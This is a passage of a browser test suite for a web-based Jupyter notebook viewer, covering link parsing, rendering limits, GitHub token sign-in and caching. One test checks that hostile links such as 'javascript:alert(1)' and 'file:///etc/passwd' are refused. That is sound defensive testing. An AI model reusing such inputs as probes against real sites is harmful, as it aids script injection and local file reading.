  assert(r.rel === 'https://raw.githubusercontent.com/o/r/main/img/plot.png' && /user-images/.test(r.abs) && /x\.mp4$/.test(r.video) && r.blocked === 0, r);
  assert(r.fill === 'url(#user-content-g1)' && r.clip === "url('#user-content-c1')" && r.grad === '#user-content-g0' && r.svgLink === 'https://example.com/svg' && r.link === 'https://example.com/page', r);
  assert(r.td === 'rgb(1, 2, 3)' && r.border === '2px', r);
}));

test('#/url/ rejects data:, javascript: and file: links', async () => {
  for (const u of ['data:application/json;base64,e30=', 'javascript:alert(1)', 'file:///etc/passwd']) {
    await run({ hash: '#/url/' + encodeURIComponent(u), settle: 300 }, async ({ page, requests }) => {
      const s = await state(page);
      assert(s.cells === 0 && s.err && !requests.length, { u, s });
    });
  }
});

test('#/url/ accepts nbviewer-style forms (//host, /urls/, /url/) and loads http links over https', async () => {
  const want = [['#/url/' + encodeURIComponent('//host.example/a.ipynb'), 'https://host.example/a.ipynb'], ['#/urls/host.example/a.ipynb', 'https://host.example/a.ipynb'], ['#/url/host.example/a.ipynb', 'https://host.example/a.ipynb'], ['#/url/' + encodeURIComponent('http://host.example/a.ipynb'), 'https://host.example/a.ipynb']];
  for (const [hash, expect] of want) {
    await run({ hash, other: u => (hostOf(u) === 'host.example' ? { body: JSON.stringify(good) } : null), settle: 300 }, async ({ page, requests }) => {
      assert(requests[0] === expect && (await state(page)).cells === 1, { hash, requests });
    });
  }
});

/* ---------- limits and failures ---------- */

test('math: oversized equations become plain text quickly; normal math and macros still render', async () => {
  const t0 = Date.now();
  await run({ hash: H, settle: 300, timeout: 30000, raw: nb([md('$' + '\\frac{'.repeat(500) + 'x' + '}{1}'.repeat(500) + '$'), md('$$' + 'x+'.repeat(20000) + 'x$$')]) }, async ({ page }) => {
    const r = await page.evaluate(() => ({ skipped: document.querySelectorAll('.math-skipped').length }));
    assert(r.skipped >= 2 && Date.now() - t0 < 9000, { r, ms: Date.now() - t0 });
  });
  await run({ hash: H, settle: 300, raw: nb([md('ok $E=mc^2$ and $$\\int_0^1 x\\,dx$$'), md('$\\def\\foo{x^2}$ and $\\foo$')]) }, async ({ page }) => {
    const r = await page.evaluate(() => ({ katex: document.querySelectorAll('.katex').length, skipped: document.querySelectorAll('.math-skipped').length }));
    assert(r.katex === 4 && r.skipped === 0, r);
  });
});

test('code: a 1 MB cell is plain text and fast; a 100 KB cell is still highlighted', async () => {
  const t0 = Date.now();
  await run({ hash: H, settle: 200, raw: nb([code('x = 1\n'.repeat(Math.floor(1048576 / 6)))]) }, async ({ page }) => {
    const spans = await page.evaluate(() => document.querySelectorAll('.input pre code span').length);
    assert(spans === 0 && Date.now() - t0 < 4000, { spans, ms: Date.now() - t0 });
  });
  await run({ hash: H, settle: 200, raw: nb([code('x = 1 * 2\n'.repeat(10000))]) }, async ({ page }) => {
    assert(await page.evaluate(() => document.querySelectorAll('.input pre code span').length > 1000), 'not highlighted');
  });
});

test('failed cells show a placeholder and neighbours are intact', () => run({
  hash: H, settle: 300,
  raw: nb([md('first'), null, md('>'.repeat(20000) + ' too deep'), code('print(1)', { not: 'an array' }), code('2', [{ output_type: 'display_data', data: 'str' }, { output_type: 'stream', name: 'stdout', text: ['ok output\n'] }]), md('last')]),
  timeout: 40000,
}, async ({ page }) => {
  const r = await page.evaluate(() => ({ failed: document.querySelectorAll('.cell-failed').length, text: document.querySelector('.cells').textContent }));
  assert(r.failed >= 2 && r.text.includes('first') && r.text.includes('last') && r.text.includes('ok output'), r.failed);
}));

test('a 9 MB markdown cell of ordinary text either renders or shows a placeholder, and the tab stays alive', () => run({
  hash: H, settle: 300, timeout: 60000, raw: nb([md('word '.repeat(Math.floor(9 * 1048576 / 5))), md('last')]),
}, async ({ page }) => {
  const r = await page.evaluate(() => ({ cells: document.querySelectorAll('.cell').length, last: document.querySelector('.cells').textContent.includes('last') }));
  assert(r.cells === 2 && r.last, r);
}));

test('large files: local 10.5 MB asks first and "Open anyway" works', () => run({ hash: '', settle: 200 }, async ({ page }) => {
  const buffer = Buffer.from(JSON.stringify(nb([md('word '.repeat(Math.floor(10.5 * 1048576 / 5)))])));
  await page.setInputFiles('#file-input', { name: 'big.ipynb', mimeType: 'application/json', buffer });
  await page.waitForSelector('#big-open', { timeout: 20000 });
  await page.click('#big-open');
  await page.waitForSelector('.cell', { timeout: 60000 });
}));

test('2,000 cells render in a few seconds and the first cell appears fast', () => run({
  hash: H, timeout: 60000, waitFor: '.cell',
  raw: nb(Array.from({ length: 2000 }, (_, i) => (i % 2 ? md('text ' + i + ' $x_{' + i + '}$') : code('x = ' + i, [{ output_type: 'stream', name: 'stdout', text: ['out ' + i + '\n'] }], i)))),
}, async ({ page }) => {
  const t0 = Date.now();
  await page.waitForFunction(() => document.querySelectorAll('.cell').length >= 2000, null, { timeout: 60000 });
  assert(Date.now() - t0 < 12000, Date.now() - t0);
}));

/* ---------- storage and input robustness ---------- */

test('corrupt nbv.recent does not break the home page', async () => {
  for (const v of ['"x"', '[null]', '{"a":1}', '[{"hash":5}]', '[{"hash":"#/ok","title":5}]']) {
    await run({ hash: '', init: `localStorage.setItem('nbv.recent', ${JSON.stringify(v)})`, settle: 200 }, async ({ page }) => {
      const s = await state(page);
      assert(!s.err && await page.$('.home'), { v, s });
    });
  }
});

test('a huge link is not saved to recents and keeps the title short', () => run({
  hash: '#/url/' + encodeURIComponent('https://host.example/' + 'a'.repeat(300000) + '.ipynb'),
  other: u => (hostOf(u) === 'host.example' ? { body: JSON.stringify(good) } : null), settle: 500, timeout: 30000,
}, async ({ page }) => {
  const r = await page.evaluate(() => ({ stored: (localStorage.getItem('nbv.recent') || '').length, title: document.title.length }));
  assert(r.stored < 5000 && r.title < 200, r);
}));

test('token: invalid characters are refused on save and explained when already saved', async () => {
  await run({ hash: '', settle: 200 }, async ({ page }) => {
    await page.click('#settings-btn');
    await page.fill('#token-input', 'ghp_abc​def');
    await page.click('#settings button[value="save"]');
    assert(await page.evaluate(() => document.querySelector('#settings').open && !document.querySelector('#token-error').hidden), 'dialog closed or no message');
    assert(await page.evaluate(() => localStorage.getItem('nbv.token') === null), 'bad token was stored');
  });
  await run({ hash: '#/github/o', init: `localStorage.setItem('nbv.token', JSON.stringify('ghp_abc\\u200bdef'))`, api: [], settle: 300 }, async ({ page }) => {
    const s = await state(page);
    assert(/token looks wrong/i.test(s.err) && await page.$('#err-token'), s);
  });
});

test('input parsing: where each pasted string goes', async () => {
  const table = [
    ['jakevdp', '#/github/jakevdp'],
    ['jakevdp/PythonDataScienceHandbook', '#/github/jakevdp/PythonDataScienceHandbook'],
    ['https://github.com/o/r/blob/main/a.ipynb?plain=1#L5', '#/github/o/r/blob/main/a.ipynb'],
    ['https://raw.githubusercontent.com/o/r/main/dir/a.ipynb', '#/github/o/r/blob/main/dir/a.ipynb'],
    ['https://gist.github.com/someone/0123abcd', '#/gist/0123abcd'],
    ['https://nbviewer.org/github/o/r/blob/main/a.ipynb', '#/github/o/r/blob/main/a.ipynb'],
    ['https://nbviewer.org/gist/someone/0123abcd', '#/gist/0123abcd'],
    ['https://nbviewer.org/urls/example.com/x.ipynb', '#/url/https://example.com/x.ipynb'],
    ['https://nbviewer.org/url/example.com/x.ipynb', '#/url/https://example.com/x.ipynb'],
    ['https://colab.research.google.com/github/o/r/blob/main/a.ipynb', '#/github/o/r/blob/main/a.ipynb'],
    ['git@github.com:o/r.git', '#/github/o/r'],
    ['https://example.com/a.ipynb', '#/url/https://example.com/a.ipynb'],
  ];
  await run({ hash: '', settle: 200 }, async ({ page }) => {
    for (const [input, want] of table) {
      await page.evaluate(v => { const i = document.querySelector('#jump-input'); i.value = v; document.querySelector('#jump').requestSubmit(); }, input);
      await page.waitForTimeout(150);
      const got = await page.evaluate(() => decodeURIComponent(location.hash));
      assert(got === want, { input, want, got });
    }
  });
});

test('a blob link to a file that is not a notebook opens its folder', () => run({ hash: '#/github/o/r/blob/main/dir/README.md', api: [{ name: 'a.ipynb', path: 'dir/a.ipynb', type: 'file', size: 10 }], settle: 500 }, async ({ page }) => {
  const r = await page.evaluate(() => ({ hash: location.hash, rows: document.querySelectorAll('.listing li').length }));
  assert(r.hash === '#/github/o/r/tree/main/dir' && r.rows >= 1, r);
}));

test('Google Drive and Colab Drive links explain themselves', () => run({ hash: '#/url/' + encodeURIComponent('https://colab.research.google.com/drive/1abc'), settle: 300 }, async ({ page, requests }) => {
  const s = await state(page);
  assert(/Drive and Colab/.test(s.err) && !requests.length, s);
}));

/* ---------- notebook formats and API shapes ---------- */

test('nbformat 3 and malformed files fail cleanly', async () => {
  const v3 = cells => ({ nbformat: 3, nbformat_minor: 0, metadata: {}, worksheets: [{ cells }] });
  const ok = [v3([{ cell_type: 'heading', level: 1000000000, source: ['x'] }]), v3([{ cell_type: 'heading', level: -1, source: ['x'] }]), v3([null, { cell_type: 'markdown', source: ['ok'] }]), v3([{ cell_type: 'code', input: ['1'], outputs: [null, { output_type: 'stream', stream: 'stdout', text: ['hi'] }] }])];
  for (const body of ok) await run({ hash: H, raw: body, settle: 250 }, async ({ page }) => { const s = await state(page); assert(!s.err && s.cells >= 1, s); });
  for (const body of ['null', '[]', '"x"', '{}']) await run({ hash: H, raw: body, settle: 250 }, async ({ page }) => { const s = await state(page); assert(s.err && !/Cannot read|Invalid/.test(s.errText || ''), { body, s }); });
});

test('odd GitHub API answers give an error, not a spinner or "undefined"', async () => {
  await run({ hash: '#/github/o/r', api: u => (/repos\/o\/r$/.test(u.split('?')[0]) ? { body: '{}' } : null), settle: 600 }, async ({ page }) => {
    const s = await state(page); assert(s.err && !(await page.$('.loading')), s);
  });
  await run({ hash: '#/github/o', api: { body: '{}' }, settle: 400 }, async ({ page }) => {
    const s = await state(page); assert(s.err && !/undefined/.test(await page.evaluate(() => document.body.innerText)), s);
  });
  await run({ hash: '#/github/o/r/tree/main/', api: [{ path: 'x' }], settle: 400 }, async ({ page }) => {
    assert(!/undefined|localeCompare/.test(await page.evaluate(() => document.body.innerText)), 'broken listing');
  });
});

/* ---------- layout and accessibility ---------- */

test('320px phone: a long filename does not scroll the page sideways', () => run({
  hash: '#/github/o/r/blob/main/My_Very_Long_Notebook_Name_For_Testing_2024.ipynb', raw: good, viewport: { width: 320, height: 700 }, settle: 300,
}, async ({ page }) => assert(!(await state(page)).hscroll, 'horizontal scroll')));

test('top bar starts at the top, and loading a page does not steal focus', async () => {
  for (const opts of [{ hash: H, raw: good }, { hash: '' }]) {
    await run({ ...opts, settle: 300 }, async ({ page }) => {
      const s = await page.evaluate(() => {
        const at = document.elementFromPoint(50, 20);
        return {
          skipLink: !!document.querySelector('.skip-link'),
          barTop: document.querySelector('.bar').getBoundingClientRect().top,
          barAtPoint: !!(at && at.closest('.bar')),
          active: document.activeElement.tagName,
        };
      });
      assert(!s.skipLink && s.barTop === 0 && s.barAtPoint, s);
      // Nothing may grab focus on load: Tab has to start at the top of the page, not in the search box.
      assert(s.active === 'BODY', s);
    });
  }
});

test('home: "/" jumps into the search box, and still opens Find in a notebook', async () => {
  await run({ hash: '', settle: 300 }, async ({ page }) => {
    await page.keyboard.press('/');
    let s = await page.evaluate(() => ({ id: document.activeElement.id, value: document.activeElement.value }));
    assert(s.id === 'hero-input' && s.value === '', s);
    await page.keyboard.type('a/b');
    s = await page.evaluate(() => ({ id: document.activeElement.id, value: document.getElementById('hero-input').value }));
    assert(s.id === 'hero-input' && s.value === 'a/b', s); // a "/" typed into the box stays in the box
  });

  await run({ hash: H, raw: good, settle: 300 }, async ({ page }) => {
    await page.keyboard.press('/');
    const s = await page.evaluate(() => ({ id: document.activeElement.id, open: !document.getElementById('findbar').hidden }));
    assert(s.id === 'find-input' && s.open, s);
  });
});

/* ---------- private repos ---------- */

const tokenInit = () => localStorage.setItem('nbv.token', JSON.stringify('ghp_private_test'));

test('private repo: a saved token opens a notebook through the Contents API', async () => {
  const body = JSON.stringify(nb([md('private hello')]));
  const seen = { raw: [], api: [] };
  await run({
    hash: H, init: tokenInit,
    raw: (u, req) => { seen.raw.push(req.headers()['authorization'] || ''); return { status: 404, body: 'Not Found', type: 'text/plain' }; },
    api: (u, req) => {
      if (/\/user$/.test(u)) return { body: { login: 'me' } };
      seen.api.push({ u, auth: req.headers()['authorization'] || '' });
      return { body, type: 'application/vnd.github.raw' };
    },
  }, async ({ page }) => {
    const s = await state(page);
    assert(s.cells === 1 && /private hello/.test(await page.textContent('.cells')), s);
  });
  assert(seen.raw.length === 1 && seen.raw[0] === '', seen.raw);
  assert(seen.api.length === 1 && /^https:\/\/api\.github\.com\/repos\/o\/r\/contents\/t\.ipynb\?ref=main$/.test(seen.api[0].u)
    && seen.api[0].auth === 'Bearer ghp_private_test', seen.api);
});

test('private repo: the token is not sent to raw.githubusercontent.com, and public files stay on the raw host', async () => {
  let api = 0;
  await run({ hash: H, raw: good, api: u => { if (!/\/user$/.test(u)) api++; return { body: '{}' }; }, init: tokenInit }, async ({ page }) => {
    await page.waitForSelector('.cell');
  });
  assert(api === 0, api);
});

test('private repo: without a token the error says how to add one', () => run({
  hash: H, raw: () => ({ status: 404, body: 'Not Found', type: 'text/plain' }),
}, async ({ page }) => {
  await page.waitForSelector('.error-box');
  const s = await page.evaluate(() => ({
    err: (document.querySelector('.error-box h1') || {}).textContent || null,
    errText: (document.querySelector('.error-box p') || {}).textContent || null,
    button: !!document.getElementById('err-token'),
  }));
  assert(s.err === 'Notebook not found' && /private/i.test(s.errText) && /token/i.test(s.errText) && s.button, s);
}));

test('private repo: a rejected token is explained and offers the token dialog', () => run({
  hash: H, init: tokenInit,
  raw: () => ({ status: 404, body: 'Not Found', type: 'text/plain' }),
  api: () => ({ status: 401, body: { message: 'Bad credentials' } }),
}, async ({ page }) => {
  await page.waitForSelector('.error-box');
  const s = await page.evaluate(() => ({ h1: document.querySelector('.error-box h1').textContent, button: !!document.getElementById('err-token') }));
  assert(s.h1 === 'Token rejected' && s.button, s);
}));

// init runs in the page, so it may only use what the browser has: helpers from this file are not in scope there.
const signedInInit = () => {
  localStorage.setItem('nbv.token', JSON.stringify('ghp_private_test'));
  localStorage.setItem('nbv.oauth', 'true');
  localStorage.setItem('nbv.login', JSON.stringify('me'));
};

test('private repo: a revoked saved token stops claiming it is signed in', () => run({
  hash: '', init: signedInInit,
  api: u => (/\/user$/.test(u) ? { status: 401, body: { message: 'Bad credentials' } } : { body: '{}' }),
}, async ({ page }) => {
  await page.waitForFunction(() => document.getElementById('settings-btn').textContent === 'Sign in again', null, { timeout: 5000 });
  const s = await page.evaluate(() => ({
    text: document.getElementById('settings-btn').textContent,
    title: document.getElementById('settings-btn').title,
    kept: Boolean(JSON.parse(localStorage.getItem('nbv.token') || 'null')),
  }));
  assert(/no longer accepts/i.test(s.title), s.title);
  assert(s.kept, 'the token was thrown away instead of being reported');
  await page.click('#settings-btn');
  await page.waitForTimeout(150);
  const note = await page.evaluate(() => {
    const el = document.getElementById('token-stale');
    return { hidden: el.hidden, shown: getComputedStyle(el).display !== 'none', text: el.textContent };
  });
  assert(!note.hidden && note.shown && /no longer accepts/i.test(note.text), note);
}));

// Signing in through the GitHub App. The dev server has no Functions, so /auth is answered here.
const INSTALL = 'https://github.com/apps/nbview/installations/new';
const appSession = left => `(() => {
  if (localStorage.getItem('seeded')) return;
  localStorage.setItem('seeded', '1');
  localStorage.setItem('nbv.token', JSON.stringify('ghu_app_test'));
  localStorage.setItem('nbv.oauth', 'true');
  localStorage.setItem('nbv.login', JSON.stringify('me'));
  localStorage.setItem('nbv.install', JSON.stringify('${INSTALL}'));
  localStorage.setItem('nbv.exp', String(Date.now() + ${left}));
})()`;
const withAuth = async (ctx, { kind = 'app', logout = 204 } = {}) => {
  const revoked = [];
  // Answers take a moment, as on a real network, so a check that does not wait for one fails here and not only in CI.
  const later = () => new Promise(r => setTimeout(r, 200));
  await ctx.route('**/auth/status', async r => { await later(); return r.fulfill({ contentType: 'application/json', body: JSON.stringify({ enabled: true, kind, install: kind === 'app' ? INSTALL : '' }) }); });
  await ctx.route('**/auth/logout', async r => { await later(); revoked.push(JSON.parse(r.request().postData()).access_token); return r.fulfill({ status: logout, body: '' }); });
  return revoked;
};
const until = async (ok, what) => {
  for (const end = Date.now() + 5000; !ok();) {
    assert(Date.now() < end, what);
    await new Promise(r => setTimeout(r, 25));
  }
};
const reloadAndAwait = async (page, url) => {
  const answered = page.waitForResponse(url, { timeout: 10000 });
  await page.reload();
  await answered;
  await page.waitForTimeout(200); // what the page does with the answer
};
const shown = (page, id) => page.evaluate(i => { const el = document.getElementById(i); return Boolean(el) && el.getClientRects().length > 0; }, id);
const saved = (page, k) => page.evaluate(x => JSON.parse(localStorage.getItem('nbv.' + x)), k);

test('app sign-in: once it has ended, public repos still open and no request carries the dead token', async () => {
  const sent = [];
  await run({
    hash: '#/github/me/pub', init: appSession(-1000), serviceWorkers: 'block',
    api: (u, req) => { sent.push(req.headers().authorization || ''); return /contents/.test(u) ? { body: [{ name: 'a.ipynb', path: 'a.ipynb', type: 'file', size: 9 }] } : { body: { default_branch: 'main', name: 'pub' } }; },
  }, async ({ page }) => {
    await page.waitForSelector('.listing', { timeout: 5000 });
    assert(sent.length && sent.every(a => !a), sent);
    assert(await page.textContent('#settings-btn') === 'Sign in again', await page.textContent('#settings-btn'));
    await page.click('#settings-btn');
    assert(/sign-in has ended/i.test(await page.textContent('#token-stale')) && await shown(page, 'token-stale'), 'the dialog does not say why');
    assert(!(await shown(page, 'oauth-repos')), 'repositories offered after the sign-in ended');
  });
});
test('app sign-in: the button changes by itself when the eight hours are up', () => run({
  hash: '', init: appSession(3000), serviceWorkers: 'block', api: () => ({ body: { login: 'me' } }),
}, async ({ page }) => {
  assert(await page.textContent('#settings-btn') === '@me', await page.textContent('#settings-btn'));
  await page.waitForFunction(() => document.getElementById('settings-btn').textContent === 'Sign in again', null, { timeout: 8000 });
}));
test('app sign-in: a private repo that was not picked offers the repository list', () => run({
  hash: '#/github/me/secret', init: appSession(3600000), serviceWorkers: 'block',
  api: u => (/\/user$/.test(u) ? { body: { login: 'me' } } : { status: 404, body: { message: 'Not Found' } }),
}, async ({ page }) => {
  await page.waitForSelector('.error-box');
  assert(await page.getAttribute('#err-repos', 'href') === INSTALL, 'no repository link');
  assert(!(await page.$('#err-token')), 'still asks for a token');
  assert(/owner’s approval/.test(await page.textContent('.error-box')), await page.textContent('.error-box'));
}));
test('app sign-in: the dialog swaps the sign-in button for the repository list', () => run({
  hash: '', init: appSession(3600000), serviceWorkers: 'block', api: () => ({ body: { login: 'me' } }),
}, async ({ page, ctx }) => {
  const revoked = await withAuth(ctx);
  await page.click('#settings-btn');
  await page.waitForFunction(() => !document.getElementById('oauth-block').hidden);
  assert(await shown(page, 'oauth-install') && !(await shown(page, 'oauth-btn')), 'wrong button');
  assert(await shown(page, 'oauth-hint-app') && !(await shown(page, 'oauth-hint-classic')), 'wrong explanation');
  assert(await page.inputValue('#token-input') === '', 'the sign-in token is shown for editing');
  await page.click('#settings button[value="save"]');
  assert(await saved(page, 'token') === 'ghu_app_test', 'Save with an empty box signed the reader out');
  await page.click('#settings-btn');
  await page.click('#settings button[value="clear"]');
  await page.waitForFunction(() => document.getElementById('settings-btn').textContent === 'Private repos');
  await until(() => revoked.length, 'signing out did not revoke the token');
  assert(revoked.join() === 'ghu_app_test', revoked);
  for (const k of ['token', 'oauth', 'exp', 'install', 'login']) assert(await saved(page, k) === null, k + ' was left behind');
}));
test('app sign-in: a first sign-in asks for repositories, and a pasted token clears the end time', () => run({
  hash: '', serviceWorkers: 'block',
  api: u => (/installations/.test(u) ? { body: { total_count: 0, installations: [] } } : { body: { login: 'me' } }),
}, async ({ page, ctx }) => {
  await withAuth(ctx);
  await page.evaluate(install => window.postMessage({ type: 'nbv-token', token: 'ghu_fresh', expiresIn: 28800, install }, location.origin), INSTALL);
  await page.waitForFunction(() => document.getElementById('settings').open, null, { timeout: 5000 });
  assert(await shown(page, 'oauth-none') && await shown(page, 'oauth-install'), 'no prompt to pick repositories');
  const left = await saved(page, 'exp') - Date.now();
  assert(left > 28700000 && left <= 28800000, left);
  await page.fill('#token-input', 'github_pat_pasted');
  await page.click('#settings button[value="save"]');
  await page.waitForFunction(() => document.getElementById('settings-btn').textContent === 'Token saved');
  assert(await saved(page, 'token') === 'github_pat_pasted' && await saved(page, 'exp') === null && await saved(page, 'oauth') === null, 'the pasted token inherited the sign-in');
}));
test('app sign-in: a saved read-and-write token is revoked and replaced by a new sign-in', () => run({
  hash: '', serviceWorkers: 'block', api: () => ({ body: { login: 'me' } }),
}, async ({ page, ctx }) => {
  const seed = () => page.evaluate(() => { localStorage.setItem('nbv.token', '"gho_old"'); localStorage.setItem('nbv.oauth', 'true'); });
  // GitHub could not revoke it: it stays, so the next visit can try again.
  const failed = await withAuth(ctx, { logout: 502 });
  await seed();
  await reloadAndAwait(page, '**/auth/logout');
  assert(failed.join() === 'gho_old' && await saved(page, 'token') === 'gho_old', 'a token that is still alive was forgotten');
  const done = await withAuth(ctx);
  await page.reload();
  await page.waitForFunction(() => document.getElementById('settings-btn').textContent === 'Sign in again', null, { timeout: 5000 });
  assert(done.join() === 'gho_old' && await saved(page, 'token') === null, done);
  await page.click('#settings-btn');
  assert(/now read-only/.test(await page.textContent('#token-stale')), await page.textContent('#token-stale'));
  await page.waitForFunction(() => !document.getElementById('oauth-block').hidden, null, { timeout: 5000 });
  assert(await shown(page, 'oauth-btn'), 'no way to sign in again');
  // With only the older sign-in configured, nothing is revoked.
  const kept = await withAuth(ctx, { kind: 'oauth' });
  await page.evaluate(() => localStorage.clear());
  await seed();
  await reloadAndAwait(page, '**/auth/status');
  assert(!kept.length && await saved(page, 'token') === 'gho_old', 'the older sign-in lost its token');
}));
test('app sign-in: your own list keeps public repos the App was not given', () => run({
  hash: '#/github/me', init: appSession(3600000), serviceWorkers: 'block',
  api: u => {
    const repo = (name, priv, at) => ({ name, full_name: 'me/' + name, private: priv, updated_at: at, owner: { login: 'me' } });
    if (/\/user\/repos/.test(u)) return { body: [repo('picked', true, '2026-01-02')] };
    if (/\/users\/me\/repos/.test(u)) return { body: [repo('open', false, '2026-01-03'), repo('older', false, '2026-01-01')] };
    return { body: { login: 'me' } };
  },
}, async ({ page }) => {
  await page.waitForSelector('.listing');
  const names = await page.$$eval('.listing .name', els => els.map(e => e.textContent));
  assert(names.join() === 'open,picked,older', names);
  assert(await page.getAttribute('#list-repos', 'href') === INSTALL, 'no way to add private repositories');
}));
test('private repo: a working saved token still names the account', () => run({
  hash: '', init: signedInInit,
  api: u => (/\/user$/.test(u) ? { body: { login: 'octocat' } } : { body: '{}' }),
}, async ({ page }) => {
  await page.waitForFunction(() => localStorage.getItem('nbv.login') === '"octocat"', null, { timeout: 5000 });
  const s = await page.evaluate(() => ({
    text: document.getElementById('settings-btn').textContent,
    title: document.getElementById('settings-btn').title,
    note: document.getElementById('token-stale').hidden,
  }));
  assert(s.text === '@octocat' && s.title === 'Signed in as octocat', s);
  assert(s.note, 'a working token showed the stale note');
}));

test('private repos: compare notebooks from two different private repos', async () => {
  const a = JSON.stringify(nb([md('from repo alpha')]));
  const b = JSON.stringify(nb([md('from repo beta')]));
  const urlA = 'https://raw.githubusercontent.com/me/alpha/main/a.ipynb';
  const urlB = 'https://raw.githubusercontent.com/me/beta/main/b.ipynb';
  const calls = [];
  await run({
    hash: '#/compare/links/' + encodeURIComponent(urlA) + '/' + encodeURIComponent(urlB),
    init: tokenInit,
    raw: () => ({ status: 404, body: 'Not Found', type: 'text/plain' }),
    api: (u, req) => {
      if (/\/user$/.test(u)) return { body: { login: 'me' } };
      calls.push({ u, auth: req.headers()['authorization'] || '' });
      return { body: /\/me\/alpha\//.test(u) ? a : b, type: 'application/vnd.github.raw' };
    },
  }, async ({ page }) => {
    await page.waitForSelector('.diffview');
    const text = await page.textContent('.diffview');
    assert(/from repo alpha/.test(text) && /from repo beta/.test(text), text.slice(0, 200));
  });
  assert(calls.length === 2 && calls.every(c => c.auth === 'Bearer ghp_private_test'), calls);
});

test('GitHub API: an expired folder listing revalidates with its ETag and reuses the body', async () => {
  const seen = [];
  const body = [{ name: 't.ipynb', path: 't.ipynb', type: 'file', size: 12, sha: 'a'.repeat(40), html_url: 'https://github.com/o/r/blob/main/t.ipynb' }];
  await run({
    hash: '#/github/o/r/tree/main', settle: 400,
    api: (u, req) => {
      if (/\/repos\/o\/r$/.test(u.split('?')[0])) return { body: { default_branch: 'main' } };
      if (!/\/contents(\?|\/|$)/.test(u)) return null;
      const inm = req.headers()['if-none-match'] || '';
      seen.push(inm);
      return inm === '"listing-v1"'
        ? { status: 304, headers: { etag: '"listing-v1"' } }
        : { body, headers: { etag: '"listing-v1"' } };
    },
  }, async ({ page }) => {
    await page.waitForSelector('.listing .entry');
    assert(/t\.ipynb/.test(await page.textContent('#listing')), 'first load did not render the folder');
    const expire = () => page.evaluate(() => {
      for (const k of Object.keys(sessionStorage)) {
        if (!k.startsWith('nbv.c:')) continue;
        const v = JSON.parse(sessionStorage.getItem(k));
        v.t = 0;
        sessionStorage.setItem(k, JSON.stringify(v));
      }
    });
    await expire();
    await page.evaluate(() => { location.hash = '#/'; });
    await page.waitForTimeout(150);
    await page.evaluate(() => { location.hash = '#/github/o/r/tree/main'; });
    await page.waitForSelector('.listing .entry');
    assert(/t\.ipynb/.test(await page.textContent('#listing')), 'the 304 did not reuse the stored folder');
    assert(!(await page.evaluate(() => Boolean(document.querySelector('.error-box')))), 'the revalidated folder showed an error');
  });
  assert(seen.length === 2 && seen[0] === '' && seen[1] === '"listing-v1"', seen);
});

test('GitHub API: an expired history list revalidates and keeps its commits', async () => {
  const seen = [];
  const sha = 'a'.repeat(40), parent = 'b'.repeat(40);
  await run({
    hash: H, settle: 400,
    raw: () => ({ body: JSON.stringify(newNb) }),
    api: (u, req) => {
      if (!/\/commits\?/.test(u)) return null;
      const inm = req.headers()['if-none-match'] || '';
      seen.push(inm);
      return inm === '"history-v1"'
        ? { status: 304, headers: { etag: '"history-v1"' } }
        : { body: [{ sha, parents: [{ sha: parent }], commit: { message: 'Tidy the intro', author: { date: '2026-01-02T03:04:05Z' } } }], headers: { etag: '"history-v1"' } };
    },
  }, async ({ page }) => {
    await page.click('#compare-btn');
    await page.waitForSelector('.commit-item');
    assert(/Tidy the intro/.test(await page.textContent('.commit-item')), 'first list did not render');
    await page.evaluate(() => document.querySelector('#compare-dialog').close());
    await page.evaluate(() => {
      for (const k of Object.keys(sessionStorage)) {
        if (!k.startsWith('nbv.c:')) continue;
        const v = JSON.parse(sessionStorage.getItem(k));
        v.t = 0;
        sessionStorage.setItem(k, JSON.stringify(v));
      }
    });
    await page.click('#compare-btn');
    await page.waitForSelector('.commit-item');
    assert(/Tidy the intro/.test(await page.textContent('.commit-item')), 'the 304 did not reuse the stored commits');
    assert(await page.evaluate(() => document.querySelector('#compare-error').hidden), 'the revalidated list showed an error');
  });
  assert(seen.length === 2 && seen[0] === '' && seen[1] === '"history-v1"', seen);
});

test('GitHub API: a signed-out copy lasts half an hour, a signed-in one revalidates after five minutes', async () => {
  const seen = [];
  const body = [{ name: 't.ipynb', path: 't.ipynb', type: 'file', size: 12, sha: 'a'.repeat(40), html_url: 'https://github.com/o/r/blob/main/t.ipynb' }];
  const age = (page, mins) => page.evaluate(m => {
    for (const k of Object.keys(sessionStorage)) {
      if (!k.startsWith('nbv.c:')) continue;
      const v = JSON.parse(sessionStorage.getItem(k));
      v.t -= m * 60000;
      sessionStorage.setItem(k, JSON.stringify(v));
    }
  }, mins);
  await run({
    hash: '#/github/o/r/tree/main', settle: 400,
    api: (u, req) => {
      if (/\/repos\/o\/r$/.test(u.split('?')[0])) return { body: { default_branch: 'main' } };
      if (!/\/contents(\?|\/|$)/.test(u)) return null;
      seen.push({ inm: req.headers()['if-none-match'] || '', auth: Boolean(req.headers().authorization) });
      return seen.length === 1 ? { body, headers: { etag: '"listing-v1"' } } : { status: 304, headers: { etag: '"listing-v1"' } };
    },
  }, async ({ page }) => {
    await page.waitForSelector('.listing .entry');
    const revisit = async (mins) => {
      await age(page, mins);
      await page.evaluate(() => { location.hash = '#/'; });
      await page.waitForTimeout(150);
      await page.evaluate(() => { location.hash = '#/github/o/r/tree/main'; });
      await page.waitForSelector('.listing .entry');
    };
    await revisit(10);
    assert(seen.length === 1, 'a signed-out copy older than five minutes was requested again');
    assert(/t\.ipynb/.test(await page.textContent('#listing')), 'the reused copy did not render');
    await page.evaluate(() => localStorage.setItem('nbv.token', JSON.stringify('ghp_' + 'a'.repeat(30))));
    await revisit(10);
    assert(seen.length === 2, 'a signed-in copy older than five minutes was not revalidated');
    assert(seen[1].inm === '"listing-v1"', seen);
    assert(seen[1].auth, 'the revalidation did not carry the token');
  });
});

test('GitHub API: a signed-out copy lasts half an hour, a signed-in one revalidates after five minutes', async () => {
  const seen = [];
  const body = [{ name: 't.ipynb', path: 't.ipynb', type: 'file', size: 12, sha: 'a'.repeat(40), html_url: 'https://github.com/o/r/blob/main/t.ipynb' }];
  await run({
    hash: '#/github/o/r/tree/main', settle: 400,
    api: (u, req) => {
      if (/\/repos\/o\/r$/.test(u.split('?')[0])) return { body: { default_branch: 'main' } };
      if (!/\/contents(\?|\/|$)/.test(u)) return null;
      seen.push(req.headers()['if-none-match'] || '');
      return seen.length === 1
        ? { body, headers: { etag: '"listing-v1"' } }
        : { status: 304, headers: { etag: '"listing-v1"' } };
    },
  }, async ({ page }) => {
    await page.waitForSelector('.listing .entry');
    const revisit = async (mins) => {
      await page.evaluate(m => {
        for (const k of Object.keys(sessionStorage)) {
          if (!k.startsWith('nbv.c:')) continue;
          const v = JSON.parse(sessionStorage.getItem(k));
          v.t -= m * 60000;
          sessionStorage.setItem(k, JSON.stringify(v));
